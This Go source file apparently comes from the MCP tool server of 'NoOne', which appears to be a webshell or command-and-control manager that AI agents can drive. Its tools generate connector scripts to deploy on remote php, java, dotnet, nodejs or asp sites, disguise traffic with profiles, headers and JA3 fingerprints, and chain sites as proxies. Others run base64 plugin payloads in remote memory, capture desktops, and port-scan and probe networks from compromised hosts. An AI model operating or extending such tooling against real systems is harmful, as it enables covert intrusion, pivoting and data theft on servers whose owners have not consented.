	PluginID      string `json:"plugin_id,omitempty" jsonschema:"Custom plugin ID (required when builtin_id is omitted)"`
	PluginVer     string `json:"plugin_ver,omitempty" jsonschema:"Custom plugin version (required when builtin_id is omitted)"`
	Entry         string `json:"entry,omitempty" jsonschema:"Optional entry class or function name for custom plugin"`
	PayloadBase64 string `json:"payload_base64,omitempty" jsonschema:"Base64-encoded custom plugin payload bytes (required when builtin_id is omitted)"`
}

type execPluginArgs struct {
	SiteID        string            `json:"site_id" jsonschema:"Target site ID (requires per-site plugin:manage authorization)"`
	PluginID      string            `json:"plugin_id" jsonschema:"Plugin ID to execute on the target site"`
	PluginVer     string            `json:"plugin_ver,omitempty" jsonschema:"Optional plugin version"`
	Entry         string            `json:"entry,omitempty" jsonschema:"Optional entry class or function name"`
	PayloadBase64 string            `json:"payload_base64,omitempty" jsonschema:"Optional base64-encoded inline plugin payload bytes"`
	Cache         bool              `json:"cache,omitempty" jsonschema:"Whether to cache inline payload in remote connector memory (default false)"`
	Args          map[string]string `json:"args,omitempty" jsonschema:"Optional key-value string arguments passed to the plugin"`
	TimeoutMS     uint32            `json:"timeout_ms,omitempty" jsonschema:"Optional execution timeout in milliseconds (default 10000)"`
}

func (a execPluginArgs) opsecOperationID() string {
	_, opID := builtinExecPluginPolicy(a.PluginID, a.Args)
	return opID
}

type unloadPluginArgs struct {
	SiteID   string `json:"site_id" jsonschema:"Target site ID (requires per-site plugin:manage authorization)"`
	PluginID string `json:"plugin_id" jsonschema:"Cached plugin ID to unload from remote memory, or '*' to unload all cached plugins"`
}

type captureDesktopArgs struct {
	SiteID         string `json:"site_id" jsonschema:"Target Java or Windows .NET site ID (requires per-site plugin:manage authorization)"`
	Action         string `json:"action,omitempty" jsonschema:"Action: probe (default) or capture"`
	Target         string `json:"target,omitempty" jsonschema:"Capture target: primary (default), all, or display"`
	DisplayIndex   *int   `json:"display_index,omitempty" jsonschema:"Display index from probe when target is display (0-32)"`
	OutputPath     string `json:"output_path,omitempty" jsonschema:"Explicit target PNG path; omitted writes a runtime temporary file when allowed_roots is not configured"`
	Overwrite      bool   `json:"overwrite,omitempty" jsonschema:"Allow replacing an existing regular PNG file"`
	Inline         bool   `json:"inline,omitempty" jsonschema:"Return complete Base64 PNG data and an MCP image content block (default false)"`
	MaxInlineBytes *int   `json:"max_inline_bytes,omitempty" jsonschema:"Maximum raw PNG bytes eligible for inline return (1024-524288, default 262144)"`
}

func (s *Server) siteOnboardingTools() []ToolSpec {
	return []ToolSpec{
		newToolSpec(
			"list_sites",
			"List active websites managed by NoOne along with each site's current per-site plugin authorizations.",
			"site_onboarding",
			"",
			nil,
			func(ctx context.Context, _ *mcp.CallToolRequest, _ emptyArgs) (*mcp.CallToolResult, map[string]any, error) {
				sites, err := s.app.ListSites(ctx, false)
				if err != nil {
					return errToolResult(err), nil, nil
				}
				perms, _ := s.app.ListMCPSitePermissions(ctx)
				permBySite := make(map[string]store.MCPSitePermission, len(perms))
				for _, p := range perms {
					permBySite[p.SiteID] = p
				}
				out := make([]map[string]any, 0, len(sites))
				for _, st := range sites {
					p, ok := permBySite[st.ID]
					out = append(out, s.enrichMCPSiteWithPerm(st, p, ok))
				}
				return nil, map[string]any{"sites": out}, nil
			},
		),
		newToolSpec(
			"get_site",
			"Get metadata and current plugin authorizations for a single website.",
			"site_onboarding",
			"",
			nil,
			func(ctx context.Context, _ *mcp.CallToolRequest, args siteIDArgs) (*mcp.CallToolResult, map[string]any, error) {
				site, err := s.app.GetSite(ctx, args.SiteID)
				if err != nil {
					return errToolResult(app.ErrAccessDenied), nil, nil //nolint:nilerr // unknown site denies uniformly as MCP tool error result
				}
				return nil, map[string]any{"site": s.enrichMCPSite(ctx, *site)}, nil
			},
		),
		newToolSpec(
			"create_site",
			"Create a new managed website (java, php, dotnet, nodejs, or asp) paired with a traffic profile (traffic_profile_id, defaulting to nnep-http-raw-v1). The site inherits the profile's connection password/PSK and HTTP contract from the local workspace database. Supports optional custom_headers and custom_query_params for traffic gates.",
			"site_onboarding",
			"",
			[]string{"site.create"},
			func(ctx context.Context, _ *mcp.CallToolRequest, args createSiteArgs) (*mcp.CallToolResult, map[string]any, error) {
				actor := actorFromCtx(ctx)
				if proxySiteID := strings.TrimSpace(args.ProxySiteID); proxySiteID != "" {
					if permErr := s.app.VerifyMCPProxyChainPermission(ctx, proxySiteID); permErr != nil {
						s.app.LogMCPDenied(ctx, actor.ClientID, actor.RequestID, "mcp.create_site", proxySiteID, "", "mcp_proxy_site_unauthorized")
						return errToolResult(permErr), nil, nil
					}
				}
				site, err := s.app.CreateSiteAs(ctx, actor, app.CreateSiteInput{
					GroupID:           args.GroupID,
					Name:              args.Name,
					Runtime:           args.Runtime,
					Endpoint:          args.Endpoint,
					ProxyMode:         args.ProxyMode,
					ProxyURL:          args.ProxyURL,
					ProxySiteID:       args.ProxySiteID,
					TLSVerify:         args.TLSVerify,
					CACertPEM:         args.CACertPEM,
					TLSFingerprint:    args.TLSFingerprint,
					TLSJA3:            args.TLSJA3,
					CustomHeaders:     args.CustomHeaders,
					CustomQueryParams: args.CustomQueryParams,
					TrafficProfile:    args.TrafficProfile,
					TrafficProfileID:  args.TrafficProfileID,
				})
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, map[string]any{
					"site":      s.enrichMCPSite(ctx, *site),
					"next_step": "Call download_script with site_id to generate and save the inline-PSK script for deployment.",
				}, nil
			},
		),
		newToolSpec(
			"update_site",
			"Update site configuration, runtime, and the active traffic profile. Traffic profile changes update the online connection contract.",
			"site_onboarding",
			"",
			[]string{"site.update"},
			func(ctx context.Context, _ *mcp.CallToolRequest, args updateSiteArgs) (*mcp.CallToolResult, map[string]any, error) {
				actor := actorFromCtx(ctx)
				var checkProxySiteID string
				if args.ProxySiteID != nil {
					checkProxySiteID = strings.TrimSpace(*args.ProxySiteID)
				} else if args.ProxyMode != nil {
					mode := strings.ToLower(strings.TrimSpace(*args.ProxyMode))
					if mode == "site_proxy" || mode == "site" {
						if cur, gErr := s.app.GetSite(ctx, args.SiteID); gErr == nil && cur != nil {
							checkProxySiteID = strings.TrimSpace(cur.ProxySiteID)
						}
					}
				}
				if checkProxySiteID != "" {
					if permErr := s.app.VerifyMCPProxyChainPermission(ctx, checkProxySiteID); permErr != nil {
						s.app.LogMCPDenied(ctx, actor.ClientID, actor.RequestID, "mcp.update_site", checkProxySiteID, "", "mcp_proxy_site_unauthorized")
						return errToolResult(permErr), nil, nil
					}
				}
				in := app.UpdateSiteInput{
					GroupID:        args.GroupID,
					Name:           args.Name,
					Runtime:        args.Runtime,
					Endpoint:       args.Endpoint,
					ProxyMode:      args.ProxyMode,
					ProxyURL:       args.ProxyURL,
					ProxySiteID:    args.ProxySiteID,
					TLSVerify:      args.TLSVerify,
					CACertPEM:      args.CACertPEM,
					TLSFingerprint: args.TLSFingerprint,
					TLSJA3:         args.TLSJA3,
				}
				if args.CustomHeaders != nil {
					h := args.CustomHeaders
					in.CustomHeaders = &h
				}
				if args.CustomQueryParams != nil {
					q := args.CustomQueryParams
					in.CustomQueryParams = &q
				}
				in.TrafficProfile = args.TrafficProfile
				in.TrafficProfileID = args.TrafficProfileID
				site, err := s.app.UpdateSiteAs(ctx, actor, args.SiteID, in)
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, map[string]any{"site": s.enrichMCPSite(ctx, *site)}, nil
			},
		),
		newToolSpec(
			"download_script",
			"Compile only the requested deployment script with an optional traffic profile and save it in the workspace. The operation updates pending_hash and does not change the site's online connection profile or deployed hash.",
			"site_onboarding",
			"",
			[]string{"site.download_script"},
			func(ctx context.Context, _ *mcp.CallToolRequest, args downloadScriptArgs) (*mcp.CallToolResult, map[string]any, error) {
				actor := actorFromCtx(ctx)
				targetProfile := args.TrafficProfile
				if targetProfile == nil && strings.TrimSpace(args.TrafficProfileID) != "" {
					profile, profileErr := s.app.GetTrafficProfile(ctx, args.TrafficProfileID)
					if profileErr != nil {
						return errToolResult(profileErr), nil, nil
					}
					targetProfile = profile
				}
				dl, err := s.app.DownloadScriptToWorkspaceWithAllOptions(ctx, actor, args.SiteID, args.SaveAs, args.Profile, args.JavaOptions, args.DotNetOptions, targetProfile)
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				out := map[string]any{
					"site_id":                dl.SiteID,
					"runtime":                dl.Script.Runtime,
					"profile":                dl.Script.Profile,
					"filename":               dl.Script.Filename,
					"content_type":           dl.Script.ContentType,
					"local_path":             dl.LocalPath,
					"size_bytes":             dl.SizeBytes,
					"sha256":                 dl.Script.SHA256,
					"site_base_id_hex":       dl.Script.SiteBaseIDHex,
					"target_tier":            dl.Script.TargetTier,
					"preferred_cipher_suite": dl.Script.PreferredCipherSuite,
					"deploy_guide":           dl.Script.DeployGuide,
					"rollback_guide":         dl.Script.RollbackGuide,
					"traffic_profile_id": func() string {
						if dl.Script.TrafficProfile != nil {
							return dl.Script.TrafficProfile.ID
						}
						return ""
					}(),
					"traffic_profile_hash": func() string {
						if dl.Script.TrafficProfile != nil {
							return dl.Script.TrafficProfile.Hash
						}
						return ""
					}(),
				}
				if len(dl.Artifacts) > 0 {
					artifacts := make([]map[string]any, len(dl.Artifacts))
					for index, artifact := range dl.Artifacts {
						item := map[string]any{
							"filename":     artifact.Filename,
							"content_type": artifact.ContentType,
							"encoding":     artifact.Encoding,
							"local_path":   artifact.LocalPath,
							"size_bytes":   artifact.SizeBytes,
							"sha256":       artifact.SHA256,
						}
						if args.IncludeContent {
							item["content"] = artifact.Content
						}
						artifacts[index] = item
					}
					out["artifacts"] = artifacts
				}
				if dl.Script.ConnectorSHA256 != "" {
					out["connector_sha256"] = dl.Script.ConnectorSHA256
				}
				if dl.Script.ConnectionPatch != nil {
					out["connection_patch"] = dl.Script.ConnectionPatch
				}
				if dl.Script.Probe != nil {
					out["probe"] = dl.Script.Probe
				}
				if args.IncludeContent {
					out["content"] = dl.Script.Content
				}
				return nil, out, nil
			},
		),
		newToolSpec(
			"confirm_deployment",
			"Confirm that a generated connector script was deployed to the target site and move its pending traffic contract to deployed state.",
			"site_onboarding",
			"",
			[]string{"site.deployment.confirm"},
			func(ctx context.Context, _ *mcp.CallToolRequest, args confirmDeploymentArgs) (*mcp.CallToolResult, map[string]any, error) {
				site, err := s.app.ConfirmDeployment(ctx, actorFromCtx(ctx), args.SiteID, args.TrafficProfileHash)
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, map[string]any{"site": s.enrichMCPSite(ctx, *site)}, nil
			},
		),
		newToolSpec(
			"export_site_share_links",
			"Export one or more active sites as self-contained noone://site/v1/... share links containing full NNEP/4.0 connection credentials, inline traffic profile, headers, query parameters, TLS settings, and optional proxy URL.",
			"site_onboarding",
			"",
			[]string{"site.share"},
			func(ctx context.Context, _ *mcp.CallToolRequest, args exportSiteShareLinksArgs) (*mcp.CallToolResult, map[string]any, error) {
				includeProxy := true
				if args.IncludeProxy != nil {
					includeProxy = *args.IncludeProxy
				}
				items, err := s.app.BuildSiteShareLinksAs(ctx, actorFromCtx(ctx), app.CreateSiteShareLinksInput{
					SiteIDs:      args.SiteIDs,
					IncludeProxy: includeProxy,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				links := make([]string, 0, len(items))
				for _, it := range items {
					links = append(links, it.ShareLink)
				}
				return nil, map[string]any{
					"items": items,
					"links": links,
					"text":  strings.Join(links, "\n"),
				}, nil
			},
		),
		newToolSpec(
			"import_site_share_links",
			"Import one or more noone://site/v1/... site share links into the workspace with configurable conflict resolution (update_existing, skip_existing, or create), proxy handling (keep, clear, or override), and group placement.",
			"site_onboarding",
			"",
			[]string{"site.import"},
			func(ctx context.Context, _ *mcp.CallToolRequest, args importSiteShareLinksArgs) (*mcp.CallToolResult, map[string]any, error) {
				conflictPolicy := strings.TrimSpace(args.ConflictPolicy)
				if conflictPolicy == "" {
					conflictPolicy = app.ShareConflictUpdateExisting
				}
				proxyMode := strings.TrimSpace(args.ProxyMode)
				if proxyMode == "" {
					proxyMode = app.ShareProxyKeep
				}
				res, err := s.app.ImportSiteShareLinksAs(ctx, actorFromCtx(ctx), app.ImportSiteShareInput{
					RawText:           args.RawText,
					Links:             args.Links,
					GroupID:           args.GroupID,
					PreserveGroupPath: args.PreserveGroupPath,
					ConflictPolicy:    conflictPolicy,
					ProxyMode:         proxyMode,
					OverrideProxyURL:  args.OverrideProxyURL,
					NameOverride:      args.NameOverride,
				})
				if err != nil {
					return errToolResult(err), nil, nil
				}
				created := make([]map[string]any, 0, len(res.Created))
				for _, st := range res.Created {
					if st != nil {
						created = append(created, s.enrichMCPSite(ctx, *st))
					}
				}
				updated := make([]map[string]any, 0, len(res.Updated))
				for _, st := range res.Updated {
					if st != nil {
						updated = append(updated, s.enrichMCPSite(ctx, *st))
					}
				}
				skipped := make([]map[string]any, 0, len(res.Skipped))
				for _, st := range res.Skipped {
					if st != nil {
						skipped = append(skipped, s.enrichMCPSite(ctx, *st))
					}
				}
				return nil, map[string]any{
					"created": created,
					"updated": updated,
					"skipped": skipped,
				}, nil
			},
		),
	}
}

func (s *Server) trafficProfileTools() []ToolSpec {
	return []ToolSpec{
		newToolSpec(
			"list_traffic_profiles",
			"List built-in and custom HTTP traffic profiles.",
			"traffic_profile",
			"",
			nil,
			func(ctx context.Context, _ *mcp.CallToolRequest, _ emptyArgs) (*mcp.CallToolResult, map[string]any, error) {
				profiles, err := s.app.ListTrafficProfiles(ctx)
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, map[string]any{"traffic_profiles": profiles}, nil
			},
		),
		newToolSpec(
			"preview_traffic_profile",
			"Validate a traffic profile and preview its encoded request and response.",
			"traffic_profile",
			"",
			nil,
			func(ctx context.Context, _ *mcp.CallToolRequest, args previewTrafficProfileArgs) (*mcp.CallToolResult, map[string]any, error) {
				profile := args.TrafficProfile
				if profile == nil && strings.TrimSpace(args.TrafficProfileID) != "" {
					loaded, err := s.app.GetTrafficProfile(ctx, args.TrafficProfileID)
					if err != nil {
						return errToolResult(err), nil, nil
					}
					profile = loaded
				}
				if profile == nil {
					return errToolResult(fmt.Errorf("traffic_profile or traffic_profile_id is required")), nil, nil
				}
				preview, err := s.app.PreviewTrafficProfile(*profile, []byte(args.Sample), time.Unix(1700000000, 0))
				if err != nil {
					return errToolResult(err), nil, nil
				}
				hash, err := profile.ContractHash()
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, map[string]any{
					"preview":                    preview,
					"contract_hash":              hash,
					"max_non_body_carrier_bytes": traffic.MaxNonBodyCarrierBytes,
					"max_encoded_request_bytes":  preview.MaxEncodedRequestBytes,
					"max_encoded_response_bytes": preview.MaxEncodedResponseBytes,
				}, nil
			},
		),
	}
}

func (s *Server) diagTools() []ToolSpec {
	return []ToolSpec{
		newToolSpec(
			"upgrade_site_transport",
			"Stage the site's embedded stream extension and explicitly negotiate the best available persistent transport.",
			"diagnostics",
			"",
			[]string{"site.transport.upgrade"},
			func(ctx context.Context, req *mcp.CallToolRequest, args upgradeTransportArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				result, err := s.app.UpgradeSiteTransport(ctx, actorFromCtx(ctx), args.SiteID, args.Preferred)
				if errors.Is(err, store.ErrNotFound) {
					err = app.ErrAccessDenied
				}
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, map[string]any{
					"site_id":              args.SiteID,
					"active_transport":     result.ActiveTransport,
					"candidate_transports": result.CandidateTransports,
					"site":                 s.enrichMCPSite(ctx, *result.Site),
				}, nil
			},
		),
		newToolSpec(
			"downgrade_site_transport",
			"Close the site's persistent transport, unload its stream extension, and return to unary HTTP.",
			"diagnostics",
			"",
			[]string{"site.transport.downgrade"},
			func(ctx context.Context, req *mcp.CallToolRequest, args siteIDArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				result, err := s.app.DowngradeSiteTransport(ctx, actorFromCtx(ctx), args.SiteID)
				if errors.Is(err, store.ErrNotFound) {
					err = app.ErrAccessDenied
				}
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, map[string]any{
					"site_id":              args.SiteID,
					"active_transport":     result.ActiveTransport,
					"candidate_transports": result.CandidateTransports,
					"site":                 s.enrichMCPSite(ctx, *result.Site),
				}, nil
			},
		),
		newToolSpec(
			"connect_site",
			"Verify connectivity via authenticated NNEP handshake and, on first successful connection (when no snapshot exists yet), automatically collect and save the initial diag.sys_info diagnostic snapshot.",
			"diagnostics",
			"",
			[]string{"site.check_connection", "diag.collect"},
			func(ctx context.Context, req *mcp.CallToolRequest, args siteIDArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				res, err := s.app.ConnectSite(ctx, actor, args.SiteID)
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				out := map[string]any{
					"ok":               true,
					"site_id":          args.SiteID,
					"runtime_reported": res.RuntimeReported,
					"auto_collected":   res.AutoCollected,
				}
				if res.AutoCollectErr != "" {
					out["auto_collect_error"] = res.AutoCollectErr
				}
				if res.InitialSnapshot != nil {
					out["initial_snapshot"] = map[string]any{
						"snapshot_id": res.InitialSnapshot.RunID,
						"observed_at": res.InitialSnapshot.ObservedAt,
						"received_at": res.InitialSnapshot.ReceivedAt,
						"runtime":     res.InitialSnapshot.Runtime,
						"summary":     res.InitialSnapshot.SummaryText,
					}
				}
				return nil, out, nil
			},
		),
		newToolSpec(
			"check_connection",
			"Check connectivity to a website via authenticated NNEP ping without triggering snapshot collection.",
			"diagnostics",
			"",
			[]string{"site.check_connection"},
			func(ctx context.Context, req *mcp.CallToolRequest, args siteIDArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if st, getErr := s.app.GetSite(ctx, args.SiteID); getErr == nil && st != nil && strings.TrimSpace(st.ProxySiteID) != "" {
					if chainErr := s.app.VerifyMCPProxyChainPermission(ctx, st.ProxySiteID); chainErr != nil {
						return errToolResult(chainErr), nil, nil
					}
				}
				rt, err := s.app.CheckConnection(ctx, actor, args.SiteID)
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, map[string]any{"ok": true, "site_id": args.SiteID, "runtime": rt, "runtime_reported": rt}, nil
			},
		),
		newToolSpec(
			"list_snapshots",
			"List historical diagnostic snapshots for a website.",
			"diagnostics",
			"",
			nil,
			func(ctx context.Context, _ *mcp.CallToolRequest, args listSnapshotsArgs) (*mcp.CallToolResult, map[string]any, error) {
				if _, err := s.app.GetSite(ctx, args.SiteID); err != nil {
					return errToolResult(app.ErrAccessDenied), nil, nil //nolint:nilerr // unknown site denies uniformly as MCP tool error result
				}
				limit := args.Limit
				if limit <= 0 {
					limit = 20
				}
				snaps, err := s.app.ListSnapshotMetas(ctx, args.SiteID, limit)
				if err != nil {
					return errToolResult(err), nil, nil
				}
				items := make([]map[string]any, 0, len(snaps))
				for _, sn := range snaps {
					items = append(items, map[string]any{
						"snapshot_id":       sn.RunID,
						"site_id":           sn.SiteID,
						"observed_at":       sn.ObservedAt,
						"received_at":       sn.ReceivedAt,
						"schema_version":    sn.SchemaVersion,
						"collector_version": sn.CollectorVersion,
						"runtime":           sn.Runtime,
					})
				}
				return nil, map[string]any{"snapshots": items}, nil
			},
		),
		newToolSpec(
			"get_snapshot",
			"Get a diagnostic snapshot (defaults to latest succeeded snapshot in compact summary format <= 2048B).",
			"diagnostics",
			"",
			nil,
			func(ctx context.Context, _ *mcp.CallToolRequest, args getSnapshotArgs) (*mcp.CallToolResult, map[string]any, error) {
				if _, err := s.app.GetSite(ctx, args.SiteID); err != nil {
					return errToolResult(app.ErrAccessDenied), nil, nil //nolint:nilerr // unknown site denies uniformly as MCP tool error result
				}
				sn, err := s.app.GetSnapshot(ctx, args.SiteID, args.SnapshotID)
				if err != nil {
					return errToolResult(app.ErrAccessDenied), nil, nil //nolint:nilerr // missing snapshot denies uniformly as MCP tool error result
				}
				format := strings.ToLower(strings.TrimSpace(args.Format))
				if format == "" {
					format = "summary"
				}
				out := map[string]any{
					"snapshot_id":       sn.RunID,
					"site_id":           sn.SiteID,
					"observed_at":       sn.ObservedAt,
					"received_at":       sn.ReceivedAt,
					"schema_version":    sn.SchemaVersion,
					"collector_version": sn.CollectorVersion,
					"runtime":           sn.Runtime,
					"summary":           sn.SummaryText,
				}
				if format == "full" {
					var body any
					if err := json.Unmarshal([]byte(sn.BodyJSON), &body); err != nil {
						return errToolResult(err), nil, nil
					}
					out["body"] = body
				}
				return nil, out, nil
			},
		),
	}
}

func (s *Server) diagPluginTools() []ToolSpec {
	return []ToolSpec{
		newToolSpec(
			"collect_snapshot",
			"Trigger live diagnostic snapshot collection (diag.sys_info plugin; denied by default unless diag:read is authorized for this site in NoOne Desktop).",
			"diag_sys_info",
			app.ScopeDiagRead,
			[]string{"diag.collect", "mcp.collect_snapshot"},
			func(ctx context.Context, req *mcp.CallToolRequest, args collectSnapshotArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "collect_snapshot", args.SiteID, "", app.ScopeDiagRead); denied != nil {
					return denied, nil, nil
				}
				snap, run, err := s.app.CollectSnapshot(ctx, actor, args.SiteID, args.IdempotencyKey)
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				out := map[string]any{
					"run_id":  run.ID,
					"site_id": args.SiteID,
					"status":  run.Status,
				}
				if snap != nil {
					out["snapshot_id"] = snap.RunID
					out["observed_at"] = snap.ObservedAt
					out["received_at"] = snap.ReceivedAt
					out["summary"] = snap.SummaryText
				}
				return nil, out, nil
			},
		),
	}
}

func (s *Server) portScanTools() []ToolSpec {
	return []ToolSpec{
		newToolSpec(
			"scan_risk_ports",
			"Scan target IP and specified or common high-risk TCP ports from a site (net.port_scan plugin; denied by default unless port:scan is authorized for this site in NoOne Desktop).",
			"port_scan",
			app.ScopePortScan,
			[]string{"net.port_scan", "mcp.scan_risk_ports"},
			func(ctx context.Context, req *mcp.CallToolRequest, args scanRiskPortsArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "scan_risk_ports", args.SiteID, strings.TrimSpace(args.IP), app.ScopePortScan); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.ScanPorts(ctx, actor, args.SiteID, portscan.ScanRequest{
					IP:                     args.IP,
					Ports:                  args.Ports,
					PortsExpr:              args.PortsExpr,
					IncludeCommonRiskPorts: args.IncludeCommonRiskPorts,
					TimeoutMS:              args.TimeoutMS,
					Concurrency:            args.Concurrency,
					GrabBanners:            args.GrabBanners,
					Fingerprint:            args.Fingerprint,
					BannerTimeoutMS:        args.BannerTimeoutMS,
					BannerMaxBytes:         args.BannerMaxBytes,
					UDPProbePorts:          args.UDPProbePorts,
					UDPPayloadHex:          args.UDPPayloadHex,
					UDPPayloadText:         args.UDPPayloadText,
					UDPTimeoutMS:           args.UDPTimeoutMS,
					UDPMaxBytes:            args.UDPMaxBytes,
					EnhancedBudgetMS:       args.EnhancedBudgetMS,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
	}
}

func (s *Server) reconTools() []ToolSpec {
	return []ToolSpec{
		newToolSpec(
			"dns_bulk",
			"Resolve multiple DNS names from a target site in bulk with a selected record type via the net.recon plugin (requires per-site port:scan authorization).",
			"recon",
			app.ScopePortScan,
			[]string{"net.dns_bulk", "mcp.dns_bulk"},
			func(ctx context.Context, req *mcp.CallToolRequest, args reconDNSBulkArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				target := ""
				if len(args.Names) > 0 {
					target = strings.TrimSpace(args.Names[0])
				}
				if _, denied := s.authorizePluginTool(ctx, actor, "dns_bulk", args.SiteID, target, app.ScopePortScan); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.ReconDNSBulk(ctx, actor, args.SiteID, recon.DNSBulkRequest{
					Names:        recon.StringList(args.Names),
					RecordType:   args.RecordType,
					ResolverMode: args.ResolverMode,
					Server:       args.Server,
					ServerPort:   args.ServerPort,
					TimeoutMS:    args.TimeoutMS,
					Concurrency:  args.Concurrency,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"dns_query",
			"Query a single DNS name for a specific record type from a target site via the net.recon plugin (requires per-site port:scan authorization).",
			"recon",
			app.ScopePortScan,
			[]string{"net.dns_query", "mcp.dns_query"},
			func(ctx context.Context, req *mcp.CallToolRequest, args reconDNSQueryArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "dns_query", args.SiteID, strings.TrimSpace(args.Name), app.ScopePortScan); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.ReconDNSQuery(ctx, actor, args.SiteID, recon.DNSQueryRequest{
					Name:         args.Name,
					RecordType:   args.RecordType,
					ResolverMode: args.ResolverMode,
					Server:       args.Server,
					ServerPort:   args.ServerPort,
					TimeoutMS:    args.TimeoutMS,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"tcp_probe",
			"Open a TCP connection to a target host and port from a site, optionally send a payload and capture response bytes via the net.recon plugin (requires per-site port:scan authorization).",
			"recon",
			app.ScopePortScan,
			[]string{"net.tcp_probe", "mcp.tcp_probe"},
			func(ctx context.Context, req *mcp.CallToolRequest, args reconTCPProbeArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "tcp_probe", args.SiteID, strings.TrimSpace(args.Host), app.ScopePortScan); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.ReconTCPProbe(ctx, actor, args.SiteID, recon.TCPProbeRequest{
					Host:         args.Host,
					Port:         args.Port,
					PayloadHex:   args.PayloadHex,
					PayloadText:  args.PayloadText,
					ReadResponse: args.ReadResponse,
					TimeoutMS:    args.TimeoutMS,
					MaxBytes:     args.MaxBytes,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"icmp_probe",
			"Probe host reachability from a site using the system ping command or runtime fallback via the net.recon plugin (requires per-site port:scan authorization).",
			"recon",
			app.ScopePortScan,
			[]string{"net.icmp_probe", "mcp.icmp_probe"},
			func(ctx context.Context, req *mcp.CallToolRequest, args reconICMPProbeArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "icmp_probe", args.SiteID, strings.TrimSpace(args.Host), app.ScopePortScan); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.ReconICMPProbe(ctx, actor, args.SiteID, recon.ICMPProbeRequest{
					Host:      args.Host,
					TimeoutMS: args.TimeoutMS,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"udp_probe",
			"Send a UDP datagram to a target port from a site, optionally wait for and capture response bytes via the net.recon plugin (requires per-site port:scan authorization).",
			"recon",
			app.ScopePortScan,
			[]string{"net.udp_probe", "mcp.udp_probe"},
			func(ctx context.Context, req *mcp.CallToolRequest, args reconUDPProbeArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "udp_probe", args.SiteID, strings.TrimSpace(args.Host), app.ScopePortScan); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.ReconUDPProbe(ctx, actor, args.SiteID, recon.UDPProbeRequest{
					Host:           args.Host,
					Port:           args.Port,
					PayloadHex:     args.PayloadHex,
					PayloadText:    args.PayloadText,
					ExpectResponse: args.ExpectResponse,
					TimeoutMS:      args.TimeoutMS,
					MaxBytes:       args.MaxBytes,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
